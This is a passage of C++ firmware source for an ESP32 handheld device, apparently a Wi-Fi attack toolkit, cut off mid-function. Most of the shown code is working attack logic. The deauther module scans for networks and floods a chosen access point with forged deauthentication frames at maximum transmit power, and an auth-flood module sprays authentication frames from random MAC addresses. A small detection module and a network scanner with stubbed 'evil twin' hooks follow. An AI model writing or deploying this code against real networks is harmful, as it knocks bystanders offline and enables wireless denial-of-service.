static volatile uint32_t packetCount = 0;
static volatile uint32_t successCount = 0;
static volatile uint32_t consecutiveFailures = 0;

static wifi_ap_record_t selectedAp;
static uint8_t selectedChannel = 0;
static int selectedApIndex = -1;
static int networkCount = 0;
static wifi_ap_record_t* apList = nullptr;

static int currentPage = 0;
static int highlightedIndex = 0;
static volatile int packetsPerBurst = 10;
static const int networksPerPage = 14;

static bool targetPreset = false;
static bool inAttackMode = false;

static TaskHandle_t dtTxTaskHandle = NULL;
static volatile bool dtTxTaskRunning = false;
static volatile bool dtTxTaskDone = false;
static volatile bool dtHeapLow = false;

static int skullFrame = 0;

static const unsigned char* skullIcons[] = {
    bitmap_icon_skull_wifi, bitmap_icon_skull_loading_1,
    bitmap_icon_skull_loading_2, bitmap_icon_skull_loading_3,
    bitmap_icon_skull_loading_4, bitmap_icon_skull_loading_5,
    bitmap_icon_skull_loading_6, bitmap_icon_skull_loading_7
};
static const int numSkulls = 8;

static void initAttackMode() {
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_stop();
    esp_wifi_deinit();
    delayMs(50);

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();

    wifi_config_t ap_config = {};
    strncpy((char*)ap_config.ap.ssid, "FIGlicious",
            sizeof(ap_config.ap.ssid));
    ap_config.ap.ssid_len = 9;
    ap_config.ap.ssid_hidden = 1;
    ap_config.ap.max_connection = 0;
    ap_config.ap.authmode = WIFI_AUTH_OPEN;
    ap_config.ap.beacon_interval = 60000;
    esp_wifi_set_config(WIFI_IF_AP, &ap_config);

    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);
    inAttackMode = true;

    ESP_LOGI(kTag, "[DEAUTH] initAttackMode: raw ESP-IDF APSTA ready");
}

static void exitAttackMode() {
    if (!inAttackMode) return;
    esp_wifi_stop();
    esp_wifi_deinit();
    delayMs(50);
    inAttackMode = false;
    ESP_LOGI(kTag, "[DEAUTH] exitAttackMode: torn down");
}

static void sendRawFrame(const uint8_t* frame, int size) {
    esp_err_t res = esp_wifi_80211_tx(WIFI_IF_AP, frame, size, false);
    packetCount++;
    if (res == ESP_OK) {
        successCount++;
        consecutiveFailures = 0;
    } else {
        consecutiveFailures++;
    }
}

static void sendDeauthFrame(const wifi_ap_record_t* ap, uint8_t chan) {
    esp_wifi_set_channel(chan, WIFI_SECOND_CHAN_NONE);
    memcpy(deauth_frame, deauth_frame_default, sizeof(deauth_frame_default));
    memcpy(&deauth_frame[10], ap->bssid, 6);
    memcpy(&deauth_frame[16], ap->bssid, 6);
    deauth_frame[24] = 7;
    sendRawFrame(deauth_frame, sizeof(deauth_frame));
}

static void dtTxTask(void* param) {
    ESP_LOGI(kTag, "[DEAUTH] Core 0: TX task started");
    esp_wifi_set_channel(selectedChannel, WIFI_SECOND_CHAN_NONE);

    while (dtTxTaskRunning) {
        if (esp_get_free_heap_size() < 20000) {
            dtHeapLow = true;
            break;
        }
        if (consecutiveFailures > 10) {
            esp_wifi_stop();
            vTaskDelay(200 / portTICK_PERIOD_MS);
            esp_wifi_start();
            vTaskDelay(200 / portTICK_PERIOD_MS);
            esp_wifi_set_channel(selectedChannel, WIFI_SECOND_CHAN_NONE);
            consecutiveFailures = 0;
        }

        int burst = packetsPerBurst;
        for (int i = 0; i < burst && dtTxTaskRunning; i++) {
            sendDeauthFrame(&selectedAp, selectedChannel);
        }
        vTaskDelay(1);
    }

    ESP_LOGI(kTag, "[DEAUTH] Core 0: TX task exiting");
    dtTxTaskDone = true;
    vTaskDelete(NULL);
}

static void startDeauthTask() {
    dtTxTaskDone = false;
    dtTxTaskRunning = true;
    xTaskCreatePinnedToCore(dtTxTask, "DeauthTX", 8192, NULL, 1,
                            &dtTxTaskHandle, 0);
}

static void stopDeauthTask() {
    dtTxTaskRunning = false;
    if (dtTxTaskHandle) {
        uint32_t waitStart = millisNow();
        while (!dtTxTaskDone && (millisNow() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        dtTxTaskHandle = NULL;
    }
}

static bool scanInProgress = false;

bool Deauther::scanNetworks() {
    if (scanInProgress) return false;
    scanInProgress = true;

    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_disconnect();
    delayMs(100);

    uint16_t number = 32;
    wifi_ap_record_t tmp[32];
    esp_err_t err = esp_wifi_scan_start(nullptr, true);
    if (err != ESP_OK) {
        scanInProgress = false;
        return false;
    }
    err = esp_wifi_scan_get_ap_records(&number, tmp);
    if (err != ESP_OK) {
        scanInProgress = false;
        return false;
    }

    if (apList) { free(apList); apList = nullptr; }
    apList = (wifi_ap_record_t*)calloc(number, sizeof(wifi_ap_record_t));
    if (!apList) {
        scanInProgress = false;
        return false;
    }
    memcpy(apList, tmp, number * sizeof(wifi_ap_record_t));
    networkCount = number;
    currentPage = 0;
    highlightedIndex = 0;

    esp_wifi_clear_ap_list();
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);

    scanInProgress = false;
    return true;
}

int Deauther::getNetworkCount() { return networkCount; }

void Deauther::selectTarget(int index) {
    if (index >= 0 && index < networkCount) {
        selectedApIndex = index;
        selectedAp = apList[index];
        selectedChannel = apList[index].primary;
    }
}

int Deauther::getSelectedTarget() { return selectedApIndex; }

void Deauther::startAttack() {
    if (!attackRunning && selectedApIndex >= 0) {
        packetCount = 0;
        successCount = 0;
        consecutiveFailures = 0;
        attackRunning = true;
        startDeauthTask();
    }
}

void Deauther::stopAttack() {
    if (attackRunning) {
        stopDeauthTask();
        attackRunning = false;
    }
}

bool Deauther::isAttackRunning() { return attackRunning; }

uint32_t Deauther::getPacketCount() { return packetCount; }
uint32_t Deauther::getSuccessCount() { return successCount; }

float Deauther::getSuccessRate() {
    return (packetCount > 0)
        ? (float)successCount / packetCount * 100.0f
        : 0.0f;
}

void Deauther::setPacketsPerBurst(int count) {
    packetsPerBurst = count;
    if (packetsPerBurst < 1) packetsPerBurst = 1;
    if (packetsPerBurst > 100) packetsPerBurst = 100;
}

int Deauther::getPacketsPerBurst() { return packetsPerBurst; }

bool Deauther::isExitRequested() { return exitRequested; }

void Deauther::setTarget(const char* bssid, const char* ssid, int channel) {
    unsigned int b[6];
    if (sscanf(bssid, "%02X:%02X:%02X:%02X:%02X:%02X",
               &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) == 6) {
        for (int i = 0; i < 6; i++) {
            selectedAp.bssid[i] = (uint8_t)b[i];
        }
    }
    strncpy((char*)selectedAp.ssid, ssid, 32);
    selectedAp.ssid[32] = '\0';
    selectedAp.primary = channel;
    selectedAp.authmode = WIFI_AUTH_WPA2_PSK;
    selectedChannel = (uint8_t)channel;
    selectedApIndex = 0;
    targetPreset = true;
    ESP_LOGI(kTag, "[DEAUTH] Target preset: %s on ch%d", ssid, channel);
}

static void drawScanScreen() {
    fillScreen(C_BLACK);
    drawStatusBar();

    fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, C_DARK);
    drawMonoIcon(10, ICON_BAR_Y, bitmap_icon_go_back, C_MAGENTA);
    drawText(SCALE_X(175), ICON_BAR_Y + 4, "WRD", C_HOTPINK, C_DARK, 1);
    drawText(SCALE_X(215), ICON_BAR_Y + 4, "RES", C_HOTPINK, C_DARK, 1);
    drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, C_HOTPINK);

    drawText(10, 62, "SSID", C_HOTPINK, C_BLACK, 1);
    drawText(160, 62, "CH", C_HOTPINK, C_BLACK, 1);
    drawText(185, 62, "RSSI", C_HOTPINK, C_BLACK, 1);
    drawText(295, 62, "ENC", C_HOTPINK, C_BLACK, 1);
    drawLine(5, 72, 300, 72, C_VIOLET);

    int totalPages = (networkCount + networksPerPage - 1) / networksPerPage;
    if (currentPage >= totalPages) currentPage = totalPages - 1;
    if (currentPage < 0) currentPage = 0;
    int startIdx = currentPage * networksPerPage;
    int endIdx = startIdx + networksPerPage;
    if (endIdx > networkCount) endIdx = networkCount;

    int listStartY = 76;
    int lineH = 16;

    for (int i = startIdx; i < endIdx; i++) {
        int row = i - startIdx;
        int y = listStartY + (row * lineH);
        bool selected = (i == selectedApIndex);
        fillRect(0, y - 2, SCREEN_WIDTH, lineH + 3,
                 selected ? C_MAGENTA : C_BLACK);

        char truncSSID[26];
        strncpy(truncSSID, (char*)apList[i].ssid, 25);
        truncSSID[25] = '\0';
        uint16_t txtColor = selected ? C_BLACK : C_MAGENTA;
        uint16_t bgColor  = selected ? C_MAGENTA : C_BLACK;
        drawText(10, y, truncSSID, txtColor, bgColor, 1);

        char chBuf[8];
        snprintf(chBuf, sizeof(chBuf), "%2d", apList[i].primary);
        drawText(162, y, chBuf, txtColor, bgColor, 1);

        char rssiBuf[8];
        snprintf(rssiBuf, sizeof(rssiBuf), "%d", apList[i].rssi);
        drawText(185, y, rssiBuf, txtColor, bgColor, 1);

        const char* enc = "?";
        switch (apList[i].authmode) {
            case 2: enc = "WPA"; break;
            case 3: enc = "WPA2"; break;
            case 4: enc = "WPA2"; break;
            case 6: enc = "WPA3"; break;
            case 0: enc = "OPEN"; break;
            case 1: enc = "WEP"; break;
        }
        drawText(295, y, enc, txtColor, bgColor, 1);
    }

    int tabY = SCREEN_HEIGHT - 16;
    int tabBtnW = 57;
    fillRect(0, tabY, tabBtnW, 16, C_MAGENTA);
    drawText(5, tabY + 2, "Rescan", C_BLACK, C_MAGENTA, 1);
    fillRect(SCALE_X(117), tabY, tabBtnW, 16, C_DARK);
    drawText(SCALE_X(122), tabY + 2, "Prev", C_MAGENTA, C_DARK, 1);
    fillRect(SCALE_X(177), tabY, tabBtnW, 16, C_DARK);
    drawText(SCALE_X(182), tabY + 2, "Next", C_MAGENTA, C_DARK, 1);
}

static void drawAttackScreen() {
    fillScreen(C_BLACK);
    drawStatusBar();

    drawText(10, 62, "TARGET:", C_HOTPINK, C_BLACK, 1);
    drawText(60, 62, (char*)selectedAp.ssid, C_MAGENTA, C_BLACK, 1);
    drawText(10, 78, "CH:", C_HOTPINK, C_BLACK, 1);
    char chBuf[8];
    snprintf(chBuf, sizeof(chBuf), "%d", selectedChannel);
    drawText(35, 78, chBuf, C_MAGENTA, C_BLACK, 1);

    drawLine(5, 92, 300, 92, C_VIOLET);
    drawText(10, 100, "Status:", C_HOTPINK, C_BLACK, 1);
    drawText(60, 100,
             attackRunning ? "ATTACKING" : "READY",
             attackRunning ? C_MAGENTA : C_GUNMETAL, C_BLACK, 1);

    drawText(10, 116, "Pkts:", C_HOTPINK, C_BLACK, 1);
    char pkBuf[16];
    snprintf(pkBuf, sizeof(pkBuf), "%" PRIu32, packetCount);
    drawText(50, 116, pkBuf, C_MAGENTA, C_BLACK, 1);

    drawText(10, 132, "OK:", C_HOTPINK, C_BLACK, 1);
    snprintf(pkBuf, sizeof(pkBuf), "%" PRIu32, successCount);
    drawText(35, 132, pkBuf, C_GREEN, C_BLACK, 1);

    drawText(10, 148, "Burst:", C_HOTPINK, C_BLACK, 1);
    snprintf(pkBuf, sizeof(pkBuf), "%d", packetsPerBurst);
    drawText(55, 148, pkBuf, C_MAGENTA, C_BLACK, 1);

    fillRect(SCALE_X(70), SCALE_Y(177), 30, 20, C_DARK);
    drawText(SCALE_X(75), SCALE_Y(177) + 2, "-", C_MAGENTA, C_DARK, 1);
    fillRect(SCALE_X(150), SCALE_Y(177), 30, 20, C_DARK);
    drawText(SCALE_X(155), SCALE_Y(177) + 2, "+", C_MAGENTA, C_DARK, 1);

    int tabY = SCREEN_HEIGHT - 16;
    int tabBtnW = 57;
    fillRect(0, tabY, tabBtnW, 16,
             attackRunning ? C_MAGENTA : C_DARK);
    drawText(5, tabY + 2,
             attackRunning ? "Stop" : "Start",
             attackRunning ? C_BLACK : C_MAGENTA,
             attackRunning ? C_MAGENTA : C_DARK, 1);
    fillRect(SCALE_X(177), tabY, tabBtnW, 16, C_DARK);
    drawText(SCALE_X(182), tabY + 2, "Back", C_MAGENTA, C_DARK, 1);
}

void Deauther::setDisplay(figlicious::bsp::Display& display) { gDisplay = &display; }
void Deauther::setTouch(figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void Deauther::setup() {
    ESP_LOGI(kTag, "[DEAUTH] Initializing Deauther...");
    fillScreen(C_BLACK);
    drawStatusBar();
    exitRequested = false;

    if (initialized) {
        scanNetworks();
        drawScanScreen();
        return;
    }

    nvs_flash_init();

    if (targetPreset) {
        initAttackMode();
        packetCount = 0;
        successCount = 0;
        skullFrame = 0;
        drawAttackScreen();
        targetPreset = false;
        initialized = true;
        return;
    }

    scanNetworks();
    drawScanScreen();
    initialized = true;
    ESP_LOGI(kTag, "[DEAUTH] Ready");
}

void Deauther::loop() {
    if (!initialized) return;

    static uint32_t lastIconTap = 0;
    if (millisNow() - lastIconTap > 200) {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            if (ty >= ICON_BAR_Y && ty <= ICON_BAR_BOTTOM) {
                if (tx >= 5 && tx <= 30) {
                    if (selectedApIndex != -1) {
                        if (attackRunning) stopDeauthTask();
                        attackRunning = false;
                        selectedApIndex = -1;
                        exitAttackMode();
                        scanNetworks();
                        drawScanScreen();
                    } else {
                        exitRequested = true;
                    }
                    waitForTouchRelease();
                    lastIconTap = millisNow();
                    return;
                } else if (tx >= SCALE_X(175) && tx <= SCALE_X(210)) {
                    wardrivingEnabled = !wardrivingEnabled;
                    waitForTouchRelease();
                    lastIconTap = millisNow();
                    return;
                } else if (tx >= (SCREEN_WIDTH - 25) && tx <= SCREEN_WIDTH) {
                    if (selectedApIndex == -1) {
                        scanNetworks();
                        drawScanScreen();
                    }
                    waitForTouchRelease();
                    lastIconTap = millisNow();
                    return;
                }
            }
        }
    }

    touchButtonsUpdate();

    if (selectedApIndex == -1) {
        if (buttonPressed(BTN_UP)) {
            if (networkCount > 0 && highlightedIndex > 0) {
                highlightedIndex--;
                if (highlightedIndex < currentPage * networksPerPage)
                    currentPage--;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_DOWN)) {
            if (networkCount > 0 && highlightedIndex < networkCount - 1) {
                highlightedIndex++;
                if (highlightedIndex >= (currentPage + 1) * networksPerPage)
                    currentPage++;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_LEFT)) {
            if (currentPage > 0) {
                currentPage--;
                highlightedIndex = currentPage * networksPerPage;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_RIGHT)) {
            int totalPages =
                (networkCount + networksPerPage - 1) / networksPerPage;
            if (currentPage < totalPages - 1) {
                currentPage++;
                highlightedIndex = currentPage * networksPerPage;
                drawScanScreen();
            }
        }
        if (buttonPressed(BTN_SELECT)) {
            if (networkCount > 0 && highlightedIndex < networkCount) {
                selectedApIndex = highlightedIndex;
                selectedAp = apList[highlightedIndex];
                selectedChannel = apList[highlightedIndex].primary;
                packetCount = 0;
                successCount = 0;
                if (!inAttackMode) initAttackMode();
                drawAttackScreen();
            } else {
                scanNetworks();
                drawScanScreen();
            }
        }

        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            const int listTouchStart = SCALE_Y(72);
            const int listTouchEnd = SCREEN_HEIGHT - 25;
            const int touchRowH = SCALE_H(16);
            if (!scanning && ty >= listTouchStart && ty < listTouchEnd &&
                networkCount > 0) {
                int index =
                    (ty - listTouchStart) / touchRowH +
                    (currentPage * networksPerPage);
                if (index >= 0 && index < networkCount) {
                    selectedApIndex = index;
                    selectedAp = apList[index];
                    selectedChannel = apList[index].primary;
                    packetCount = 0;
                    successCount = 0;
                    skullFrame = 0;
                    if (!inAttackMode) initAttackMode();
                    drawAttackScreen();
                    delayMs(100);
                }
            } else if (!scanning && ty >= (SCREEN_HEIGHT - 30) &&
                       ty <= SCREEN_HEIGHT) {
                const int tabY = SCREEN_HEIGHT - 16;
                const int tabBtnW = 57;
                if (tx >= 0 && tx <= tabBtnW) {
                    scanNetworks();
                    highlightedIndex = 0;
                    currentPage = 0;
                    drawScanScreen();
                    delayMs(50);
                } else if (tx >= SCALE_X(117) && tx <= SCALE_X(174)) {
                    if (currentPage > 0) {
                        currentPage--;
                        if (highlightedIndex >=
                            (currentPage + 1) * networksPerPage) {
                            highlightedIndex =
                                (currentPage + 1) * networksPerPage - 1;
                        }
                        drawScanScreen();
                        delayMs(50);
                    }
                } else if (tx >= SCALE_X(177) && tx <= SCALE_X(234)) {
                    if ((currentPage + 1) * networksPerPage < networkCount) {
                        currentPage++;
                        if (highlightedIndex < currentPage * networksPerPage) {
                            highlightedIndex = currentPage * networksPerPage;
                        }
                        drawScanScreen();
                        delayMs(50);
                    }
                }
            }
        }
    } else {
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            const int burstTouchY = SCALE_Y(177);
            if (ty >= burstTouchY && ty <= burstTouchY + 20 &&
                tx >= SCALE_X(70) && tx <= SCALE_X(100)) {
                if (packetsPerBurst > 1) {
                    packetsPerBurst -= (packetsPerBurst >= 10) ? 5 : 1;
                    if (packetsPerBurst < 1) packetsPerBurst = 1;
                    drawAttackScreen();
                    delayMs(100);
                }
            } else if (ty >= burstTouchY && ty <= burstTouchY + 20 &&
                       tx >= SCALE_X(150) && tx <= SCALE_X(180)) {
                if (packetsPerBurst < 100) {
                    packetsPerBurst += (packetsPerBurst >= 10) ? 5 : 1;
                    if (packetsPerBurst > 100) packetsPerBurst = 100;
                    drawAttackScreen();
                    delayMs(100);
                }
            } else if (ty >= (SCREEN_HEIGHT - 30) && ty <= SCREEN_HEIGHT) {
                const int tabY = SCREEN_HEIGHT - 16;
                const int tabBtnW = 57;
                if (tx >= 0 && tx <= tabBtnW) {
                    if (!attackRunning) {
                        packetCount = 0;
                        successCount = 0;
                        consecutiveFailures = 0;
                        skullFrame = 0;
                        attackRunning = true;
                        startDeauthTask();
                    } else {
                        stopDeauthTask();
                        attackRunning = false;
                    }
                    drawAttackScreen();
                    delayMs(50);
                } else if (tx >= SCALE_X(177) && tx <= SCALE_X(234)) {
                    if (attackRunning) stopDeauthTask();
                    attackRunning = false;
                    selectedApIndex = -1;
                    exitAttackMode();
                    scanNetworks();
                    drawScanScreen();
                    delayMs(50);
                }
            }
        }

        if (buttonPressed(BTN_SELECT)) {
            if (!attackRunning) {
                packetCount = 0;
                successCount = 0;
                consecutiveFailures = 0;
                skullFrame = 0;
                attackRunning = true;
                startDeauthTask();
            } else {
                stopDeauthTask();
                attackRunning = false;
            }
            drawAttackScreen();
        }
        if (buttonPressed(BTN_LEFT)) {
            if (packetsPerBurst > 1) {
                packetsPerBurst -= (packetsPerBurst >= 10) ? 5 : 1;
                if (packetsPerBurst < 1) packetsPerBurst = 1;
                drawAttackScreen();
            }
        }
        if (buttonPressed(BTN_RIGHT)) {
            if (packetsPerBurst < 100) {
                packetsPerBurst += (packetsPerBurst >= 10) ? 5 : 1;
                if (packetsPerBurst > 100) packetsPerBurst = 100;
                drawAttackScreen();
            }
        }
        if (buttonPressed(BTN_BACK)) {
            if (attackRunning) stopDeauthTask();
            attackRunning = false;
            selectedApIndex = -1;
            exitAttackMode();
            scanNetworks();
            drawScanScreen();
        }

        if (attackRunning) {
            uint32_t now = millisNow();
            if (dtHeapLow) {
                stopDeauthTask();
                attackRunning = false;
                drawAttackScreen();
                return;
            }
            static uint32_t lastSkullUpdate = 0;
            if (now - lastSkullUpdate >= 100) {
                skullFrame = (skullFrame + 1) % numSkulls;
                lastSkullUpdate = now;
            }
            static uint32_t lastStatsUpdate = 0;
            if (now - lastStatsUpdate >= 500) {
                drawAttackScreen();
                lastStatsUpdate = now;
            }
        }
    }
}

void Deauther::cleanup() {
    if (attackRunning || dtTxTaskRunning) stopDeauthTask();
    attackRunning = false;
    if (inAttackMode) exitAttackMode();
    if (apList) { free(apList); apList = nullptr; }
    networkCount = 0;
    selectedApIndex = -1;
    targetPreset = false;
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    initialized = false;
    exitRequested = false;
    ESP_LOGI(kTag, "[DEAUTH] Cleanup complete");
}

}  // namespace Deauther

// ===========================================================================
// AUTH FLOOD
// ===========================================================================

namespace AuthFlood {

static bool initialized = false;
static bool exitRequested = false;
static volatile bool floodRunning = false;
static TaskHandle_t afTxTaskHandle = NULL;
static volatile bool afTxTaskRunning = false;
static volatile bool afTxTaskDone = false;

static void afTxTask(void* param) {
    ESP_LOGI(kTag, "[AUTH] Core 0: TX task started");

    uint8_t frame[28] = {
        0xB0, 0x00, 0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x00, 0x00,
        0x01, 0x00
    };

    while (afTxTaskRunning) {
        for (int i = 10; i <= 15; i++) {
            frame[i] = (uint8_t)esp_random();
        }
        for (int i = 16; i <= 21; i++) {
            frame[i] = (uint8_t)esp_random();
        }
        esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
        vTaskDelay(1);
    }

    ESP_LOGI(kTag, "[AUTH] Core 0: TX task exiting");
    afTxTaskDone = true;
    vTaskDelete(NULL);
}

void AuthFlood::setDisplay(figlicious::bsp::Display& display) { gDisplay = &display; }
void AuthFlood::setTouch(figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void AuthFlood::setup() {
    initialized = false;
    exitRequested = false;
    floodRunning = false;

    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_APSTA);
    esp_wifi_start();
    delayMs(50);
    esp_wifi_set_max_tx_power(82);
    esp_wifi_set_ps(WIFI_PS_NONE);

    initialized = true;
    ESP_LOGI(kTag, "[AUTH] Ready");
}

void AuthFlood::loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        if (floodRunning) {
            afTxTaskRunning = false;
            if (afTxTaskHandle) {
                uint32_t waitStart = millisNow();
                while (!afTxTaskDone && (millisNow() - waitStart < 500)) {
                    vTaskDelay(10 / portTICK_PERIOD_MS);
                }
                afTxTaskHandle = NULL;
            }
            floodRunning = false;
        }
        exitRequested = true;
        return;
    }

    if (buttonPressed(BTN_SELECT)) {
        if (!floodRunning) {
            afTxTaskDone = false;
            afTxTaskRunning = true;
            floodRunning = true;
            xTaskCreatePinnedToCore(afTxTask, "AuthFloodTX", 8192, NULL, 1,
                                    &afTxTaskHandle, 0);
        } else {
            afTxTaskRunning = false;
            if (afTxTaskHandle) {
                uint32_t waitStart = millisNow();
                while (!afTxTaskDone && (millisNow() - waitStart < 500)) {
                    vTaskDelay(10 / portTICK_PERIOD_MS);
                }
                afTxTaskHandle = NULL;
            }
            floodRunning = false;
        }
    }

    drawStatusBar();
}

bool AuthFlood::isExitRequested() { return exitRequested; }

void AuthFlood::cleanup() {
    afTxTaskRunning = false;
    if (afTxTaskHandle) {
        uint32_t waitStart = millisNow();
        while (!afTxTaskDone && (millisNow() - waitStart < 500)) {
            vTaskDelay(10 / portTICK_PERIOD_MS);
        }
        afTxTaskHandle = NULL;
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    initialized = false;
    exitRequested = false;
    floodRunning = false;
    ESP_LOGI(kTag, "[AUTH] Cleanup complete");
}

}  // namespace AuthFlood

// ===========================================================================
// DEAUTH DETECT
// ===========================================================================

namespace DeauthDetect {

static bool initialized = false;
static bool exitRequested = false;
static bool scanning = false;
static volatile uint32_t deauthCount = 0;
static volatile uint32_t probeCount = 0;

static void IRAM_ATTR detectCallback(void* buf,
                                     wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t* pkt =
        reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
    if (pkt->payload[0] == 0xA0 || pkt->payload[0] == 0xC0) {
        deauthCount++;
    }
    probeCount++;
}

void DeauthDetect::setDisplay(figlicious::bsp::Display& display) { gDisplay = &display; }
void DeauthDetect::setTouch(figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void DeauthDetect::setup() {
    initialized = false;
    exitRequested = false;
    scanning = false;
    deauthCount = 0;
    probeCount = 0;

    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);
    esp_wifi_set_mode(WIFI_MODE_STA);
    delayMs(50);

    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(&detectCallback);
    esp_wifi_set_promiscuous(true);

    initialized = true;
    scanning = true;
    ESP_LOGI(kTag, "[DETECT] Ready");
}

void DeauthDetect::loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        exitRequested = true;
        return;
    }

    drawStatusBar();
}

void DeauthDetect::startScanning() { scanning = true; }
void DeauthDetect::stopScanning()  { scanning = false; }
bool DeauthDetect::isScanning()    { return scanning; }

int DeauthDetect::getDeviceCount()   { return 0; }
int DeauthDetect::getSSIDCount()     { return 0; }
int DeauthDetect::getProbeCount()    { return (int)probeCount; }
bool DeauthDetect::isExitRequested() { return exitRequested; }

const char* DeauthDetect::getSelectedSSID() { return ""; }
bool DeauthDetect::isEvilTwinRequested() { return false; }
void DeauthDetect::clearEvilTwinRequest() {}

void DeauthDetect::cleanup() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_stop();
    delayMs(50);
    initialized = false;
    exitRequested = false;
    scanning = false;
    ESP_LOGI(kTag, "[DETECT] Cleanup complete");
}

}  // namespace DeauthDetect

// ===========================================================================
// WIFI SCAN
// ===========================================================================

namespace WifiScan {

static bool initialized = false;
static bool exitRequested = false;
static bool scanning = false;

static int networkCount = 0;
static int filteredCount = 0;
static int currentFilter = 0;
static wifi_ap_record_t apRecords[32];

static int selectedIndex = -1;
static bool deauthRequested = false;
static bool cloneRequested = false;

static char selectedSSID[33] = {};
static char selectedBSSID[18] = {};
static int selectedChannel = 0;

static const char* encToString(wifi_auth_mode_t mode) {
    switch (mode) {
        case WIFI_AUTH_OPEN:      return "OPEN";
        case WIFI_AUTH_WEP:       return "WEP";
        case WIFI_AUTH_WPA_PSK:   return "WPA";
        case WIFI_AUTH_WPA2_PSK:  return "WPA2";
        case WIFI_AUTH_WPA_WPA2_PSK: return "WPA2";
        case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-ENT";
        case WIFI_AUTH_WPA3_PSK:  return "WPA3";
        case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/3";
        case WIFI_AUTH_WAPI_PSK:  return "WAPI";
        default:                  return "?";
    }
}

void WifiScan::setDisplay(figlicious::bsp::Display& display) { gDisplay = &display; }
void WifiScan::setTouch(figlicious::bsp::Touch& touch)   { gTouch   = &touch; }

void WifiScan::setup() {
    initialized = false;
    exitRequested = false;
    scanning = false;
    networkCount = 0;
    filteredCount = 0;
    currentFilter = 0;
    selectedIndex = -1;
    deauthRequested = false;
    cloneRequested = false;
    selectedSSID[0] = '\0';
    selectedBSSID[0] = '\0';
    selectedChannel = 0;

    ESP_LOGI(kTag, "[WIFI_SCAN] Ready");
}

void WifiScan::loop() {
    if (!initialized) return;

    touchButtonsUpdate();

    if (isBackButtonTapped()) {
        exitRequested = true;
        return;
    }

    drawStatusBar();
}

void WifiScan::startScan() {
    scanning = true;
    networkCount = 0;
    filteredCount = 0;
    selectedIndex = -1;

    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_disconnect();
    delayMs(100);

    uint16_t number = 32;
    esp_err_t err = esp_wifi_scan_start(nullptr, true);
    if (err != ESP_OK) {
        scanning = false;
        return;
    }
    err = esp_wifi_scan_get_ap_records(&number, apRecords);
    if (err != ESP_OK) {
        scanning = false;
        return;
    }

    networkCount = number;
    filteredCount = number;
    esp_wifi_clear_ap_list();
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(50);

    scanning = false;
}

int WifiScan::getNetworkCount() { return networkCount; }
int WifiScan::getFilteredCount() { return filteredCount; }

const char* WifiScan::getSSID(int index) {
    if (index < 0 || index >= networkCount) return "";
    return (char*)apRecords[index].ssid;
}

const char* WifiScan::getBSSID(int index) {
    static char buf[18];
    if (index < 0 || index >= networkCount) { buf[0] = '\0'; return buf; }
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             apRecords[index].bssid[0], apRecords[index].bssid[1],
             apRecords[index].bssid[2], apRecords[index].bssid[3],
             apRecords[index].bssid[4], apRecords[index].bssid[5]);
    return buf;
}

int WifiScan::getRSSI(int index) {
    if (index < 0 || index >= networkCount) return 0;
    return apRecords[index].rssi;
}

int WifiScan::getChannel(int index) {
    if (index < 0 || index >= networkCount) return 0;
    return apRecords[index].primary;
}

int WifiScan::getEncryption(int index) {
    if (index < 0 || index >= networkCount) return 0;
    return (int)apRecords[index].authmode;
}

const char* WifiScan::getEncryptionString(int index) {
    if (index < 0 || index >= networkCount) return "?";
    return encToString(apRecords[index].authmode);
}

float WifiScan::getEstimatedDistance(int index) {
    if (index < 0 || index >= networkCount) return 0.0f;
    int rssi = apRecords[index].rssi;
    if (rssi == 0) return -1.0f;
    // Simple log-distance path loss model
    float txPower = -60.0f;
    float ratio = txPower * 1.0f / rssi;
    if (ratio < 1.0f) return std::pow(ratio, 10);
    return std::pow(ratio, 3);
}

float WifiScan::getSignalQuality(int index) {
